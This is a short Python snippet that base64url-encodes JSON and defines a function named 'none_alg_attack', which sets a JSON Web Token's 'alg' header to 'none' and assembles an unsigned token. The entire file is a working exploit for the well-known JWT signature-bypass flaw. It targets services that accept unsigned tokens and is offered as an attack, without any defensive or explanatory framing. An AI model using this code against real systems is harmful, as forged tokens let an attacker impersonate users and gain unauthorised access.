import base64
import json

def _b64(data):
    raw = json.dumps(data, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")

def none_alg_attack(header, payload):
    header["alg"] = "none"
    return f"{_b64(header)}.{_b64(payload)}."
